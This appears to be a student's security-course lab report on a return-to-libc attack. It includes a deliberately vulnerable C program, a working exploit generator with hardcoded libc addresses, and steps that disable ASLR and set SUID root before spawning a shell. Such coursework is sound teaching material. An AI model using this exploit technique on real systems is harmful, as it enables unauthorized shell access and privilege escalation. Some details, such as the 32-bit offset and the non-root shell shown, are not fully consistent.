# Return-to-libc Attack Lab Report

## 📋 Table of Contents
1. [Introduction](#introduction)
2. [Theoretical Background](#theoretical-background)
3. [Environment Setup](#environment-setup)
4. [Lab Execution - Step by Step](#lab-execution---step-by-step)
5. [64-bit vs 32-bit Challenge](#64-bit-vs-32-bit-challenge)
6. [Final Attack Execution](#final-attack-execution)
7. [Conclusion](#conclusion)

---

## Introduction

### What is Return-to-libc Attack?

A **Return-to-libc attack** is a sophisticated buffer overflow technique that bypasses the **Non-Executable Stack (NX/DEP)** protection. Instead of injecting and executing custom shellcode on the stack, this attack redirects program execution to existing functions in the C library (libc), such as `system()`.

### Objective

The goal of this lab is to exploit a vulnerable program by:
1. Overflowing a buffer to overwrite the return address
2. Redirecting execution to `system("/bin/sh")`
3. Spawning a shell without injecting any executable code

### Why This Attack Works

Modern systems implement **DEP (Data Execution Prevention)** which marks the stack as non-executable. Traditional shellcode injection fails because:
- Stack memory cannot execute code
- Injected shellcode gets blocked

**Solution:** Use code that already exists in memory (libc library functions).

---

## Theoretical Background

### Stack Layout

When a function is called, the stack looks like this:

```
High Address
┌─────────────────────────┐
│ Function Arguments      │
├─────────────────────────┤
│ Return Address          │  ← We overwrite this!
├─────────────────────────┤
│ Saved Frame Pointer     │  ← EBP/RBP
├─────────────────────────┤
│ Local Variables         │  ← Buffer overflow starts here
├─────────────────────────┤
│ ...                     │
└─────────────────────────┘
Low Address
```

### Function Prologue and Epilogue

**Prologue (Function Entry):**
```assembly
push %ebp          ; Save old frame pointer
mov  %esp, %ebp    ; Set new frame pointer
sub  $N, %esp      ; Allocate space for local variables
```

**Epilogue (Function Exit):**
```assembly
mov  %ebp, %esp    ; Restore stack pointer
pop  %ebp          ; Restore old frame pointer
ret                ; Pop return address and jump
```

### Attack Strategy

```
Normal Flow:
function() → return → legitimate_code()

Attack Flow:
function() → return → system("/bin/sh") → SHELL!
```

### Required Components

| Component | Purpose |
|-----------|---------|
| `system()` address | Function to execute commands |
| `exit()` address | Clean exit after shell (optional) |
| `/bin/sh` address | Command string to execute |
| Buffer offset | Distance from buffer to return address |

---

## Environment Setup

### System Information
- **OS:** Kali Linux (64-bit)
- **Attack Type:** Return-to-libc
- **Target:** 32-bit compiled vulnerable program

### Vulnerable Program (stack.c)

```c
#include <stdio.h>
#include <string.h>

int vul_func(char *str)
{
    char buffer[50];
    strcpy(buffer, str);  // Vulnerable - no bounds checking!
    return 1;
}

int main(int argc, char **argv)
{
    char str[240];
    FILE *badfile;
    
    badfile = fopen("badfile", "r");
    fread(str, sizeof(char), 200, badfile);
    vul_func(str);
    
    printf("Returned Properly\n");
    return 1;
}
```

### Environment Address Helper (envaddr.c)

```c
#include <stdio.h>
#include <stdlib.h>

int main()
{
    char *shell = (char *)getenv("MYSHELL");
    
    if(shell){
        printf(" Value:   %s\n", shell);
        printf(" Address: %lx\n", (unsigned long)shell);
    }
    
    return 1;
}
```

### Exploit Code (ret_exp.c) - 32-bit Version

```c
#include <stdio.h>
#include <string.h>

int main()
{
    char buf[200];
    FILE *badfile;
    
    memset(buf, 0xaa, 200);
    
    // 32-bit addresses (4 bytes each)
    // Offset = 62 (buffer 50 + alignment 8 + saved ebp 4)
    
    *(unsigned int *) &buf[62] = 0xf7db6660;  // system()
    *(unsigned int *) &buf[66] = 0xf7da2db0;  // exit()
    *(unsigned int *) &buf[70] = 0xf7f2add2;  // /bin/sh
    
    badfile = fopen("./badfile", "w");
    fwrite(buf, sizeof(buf), 1, badfile);
    fclose(badfile);
    
    return 0;
}
```

---

## Lab Execution - Step by Step

### TASK 1: Initial Environment Setup

#### Step 1: Create working directory
```bash
mkdir secure-coding
cd secure-coding
```

#### Step 2: Create vulnerable program
```bash
vi stack.c
# Paste the vulnerable program code
```

#### Step 3: Compile with protections disabled
```bash
gcc -fno-stack-protector -z noexecstack -o stack stack.c
```

**Flags Explanation:**
| Flag | Purpose |
|------|---------|
| `-fno-stack-protector` | Disable stack canaries |
| `-z noexecstack` | Mark stack as non-executable |

#### Step 4: Check ASLR status
```bash
cat /proc/sys/kernel/randomize_va_space
```

#### Step 5: Disable ASLR
```bash
sudo sysctl -w kernel.randomize_va_space=0
```

#### Step 6: Set program ownership and permissions
```bash
sudo chown root stack
sudo chmod 4755 stack
```

#### Step 7: Create empty badfile
```bash
>badfile
file badfile
```

#### Step 8: Find system() and exit() addresses using GDB
```bash
gdb stack
```

**Inside GDB:**
```bash
(gdb) run
(gdb) p system
# Output: 0x7ffff7c53910 <system>

(gdb) p exit
# Output: 0x7ffff7c42aa0 <exit>

(gdb) quit
```

---

### TASK 2: Find /bin/sh Address

#### Step 9: Create and compile envaddr.c
```bash
vi envaddr.c
# Paste the envaddr.c code

gcc -o env55 envaddr.c
```

#### Step 10: Check MYSHELL variable
```bash
echo $MYSHELL
```

#### Step 11: Export MYSHELL
```bash
export MYSHELL="/bin/sh"
```

#### Step 12: Get /bin/sh address
```bash
./env55
# Output:
# Value:   /bin/sh
# Address: 7fffffffefbd
```

---

### TASK 3: Find Buffer Offset

#### Step 13: Compile with debug symbols
```bash
gcc -fno-stack-protector -z noexecstack -g -o stack_gdb stack.c
```

#### Step 14: Analyze with GDB
```bash
gdb stack_gdb
```

**Inside GDB:**
```bash
(gdb) b vul_func
(gdb) run
(gdb) p $rbp
# Output: 0x7fffffffdbc0

(gdb) disas vul_func
```

**Disassembly Output:**
```assembly
lea -0x40(%rbp),%rax   # buffer = rbp - 0x40 (64 bytes)
```

**Offset Calculation (64-bit):**
- Buffer at: `rbp - 0x40` = 64 bytes
- Saved RBP: 8 bytes
- **Total offset: 64 + 8 = 72 bytes**

---

## 64-bit vs 32-bit Challenge

### The Problem

When running the exploit on a **64-bit system**, we encountered:

```
zsh: segmentation fault ./stack
```

### Why 64-bit Failed

| Aspect | 32-bit | 64-bit |
|--------|--------|--------|
| **Calling Convention** | Arguments on **stack** | Arguments in **registers** (RDI, RSI, RDX...) |
| **Address Size** | 4 bytes | 8 bytes |
| **system() argument** | Reads from stack | Expects argument in RDI register |

In 64-bit Linux:
- First argument goes to `RDI` register
- `system()` looks for `/bin/sh` in `RDI`, not on stack
- Our stack-based payload doesn't set RDI

### The Solution

Compile the vulnerable program as **32-bit** on the 64-bit system.

#### Step 1: Install 32-bit libraries
```bash
sudo apt update
sudo apt install gcc-multilib
```

#### Step 2: Compile as 32-bit
```bash
gcc -m32 -fno-stack-protector -z noexecstack -o stack32 stack.c
```

#### Step 3: Set permissions
```bash
sudo chown root stack32
sudo chmod 4755 stack32
```

#### Step 4: Find 32-bit addresses
```bash
gdb stack32
```

**Inside GDB:**
```bash
(gdb) b main
(gdb) run
(gdb) p system
# Output: 0xf7db6660 <system>

(gdb) p exit
# Output: 0xf7da2db0 <exit>

(gdb) find &system, +9999999, "/bin/sh"
# Output: 0xf7f2add2

(gdb) quit
```

### 32-bit Addresses Obtained

| Component | Address |
|-----------|---------|
| system() | `0xf7db6660` |
| exit() | `0xf7da2db0` |
| /bin/sh | `0xf7f2add2` |

---

## Final Attack Execution

### Step 1: Update ret_exp.c with 32-bit addresses

```bash
vi ret_exp.c
```

**Final exploit code:**
```c
#include <stdio.h>
#include <string.h>

int main()
{
    char buf[200];
    FILE *badfile;
    
    memset(buf, 0xaa, 200);
    
    // 32-bit addresses
    *(unsigned int *) &buf[62] = 0xf7db6660;  // system()
    *(unsigned int *) &buf[66] = 0xf7da2db0;  // exit()
    *(unsigned int *) &buf[70] = 0xf7f2add2;  // /bin/sh
    
    badfile = fopen("./badfile", "w");
    fwrite(buf, sizeof(buf), 1, badfile);
    fclose(badfile);
    
    return 0;
}
```

### Step 2: Compile exploit
```bash
gcc ret_exp.c -o ret_exp
```

### Step 3: Generate malicious badfile
```bash
./ret_exp
```

### Step 4: Verify badfile
```bash
file badfile
# Output: badfile: data
```

### Step 5: Launch the attack!
```bash
./stack32
```

### Step 6: Verify shell access
```bash
$ whoami
aksh

$ id
uid=1000(aksh) gid=1000(aksh) groups=1000(aksh),4(adm),20(dialout)...
```

---

## Attack Flow Diagram

```
┌─────────────────────────────────────────────────────────────────┐
│                      ATTACK FLOW                                │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  1. ./ret_exp                                                   │
│     │                                                           │
│     ▼                                                           │
│  Creates "badfile" with:                                        │
│  ┌──────────────────────────────────────────┐                   │
│  │ [0xAA...] [system()] [exit()] [/bin/sh]  │                   │
│  │  62 bytes   4 bytes   4 bytes   4 bytes  │                   │
│  └──────────────────────────────────────────┘                   │
│                                                                 │
│  2. ./stack32                                                   │
│     │                                                           │
│     ▼                                                           │
│  Reads badfile → vul_func() → strcpy() overflows buffer         │
│     │                                                           │
│     ▼                                                           │
│  Return address overwritten with system() address               │
│     │                                                           │
│     ▼                                                           │
│  Function returns → Jumps to system("/bin/sh")                  │
│     │                                                           │
│     ▼                                                           │
│  ┌─────────────────┐                                            │
│  │  SHELL SPAWNED! │                                            │
│  └─────────────────┘                                            │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

---

## Conclusion

### What We Achieved

| Task | Status |
|------|--------|
| Understood stack layout | ✅ |
| Disabled security protections | ✅ |
| Found system(), exit() addresses | ✅ |
| Found /bin/sh string address | ✅ |
| Calculated buffer offset | ✅ |
| Handled 64-bit challenge | ✅ |
| Created working exploit | ✅ |
| **Spawned shell successfully** | ✅ |

### Key Learnings

1. **Non-executable stack is not enough** - Return-to-libc bypasses DEP/NX protection
2. **ASLR matters** - Must be disabled for predictable addresses
3. **Architecture differences** - 32-bit and 64-bit have different calling conventions
4. **GDB is essential** - Critical for finding addresses and debugging

### Countermeasures

| Protection | How it Helps |
|------------|--------------|
| **ASLR** | Randomizes library addresses each run |
| **Stack Canaries** | Detects buffer overflow before return |
| **RELRO** | Makes GOT read-only |
| **CFI** | Validates control flow targets |
| **PIE** | Position Independent Executable |

### Commands Summary

```bash
# Compile vulnerable program (32-bit)
gcc -m32 -fno-stack-protector -z noexecstack -o stack32 stack.c

# Disable ASLR
sudo sysctl -w kernel.randomize_va_space=0

# Set SUID permissions
sudo chown root stack32
sudo chmod 4755 stack32

# Find addresses in GDB
gdb stack32
(gdb) p system
(gdb) p exit
(gdb) find &system, +9999999, "/bin/sh"

# Compile and run exploit
gcc ret_exp.c -o ret_exp
./ret_exp
./stack32
```

---

## References

- SEED Labs - Return-to-libc Attack Lab
- Computer & Internet Security: A Hands-on Approach by Wenliang Du
- Understanding the Stack and Function Calls

---

**Lab Completed Successfully!** 🎉

*Report generated after successful execution of Return-to-libc attack on Kali Linux*
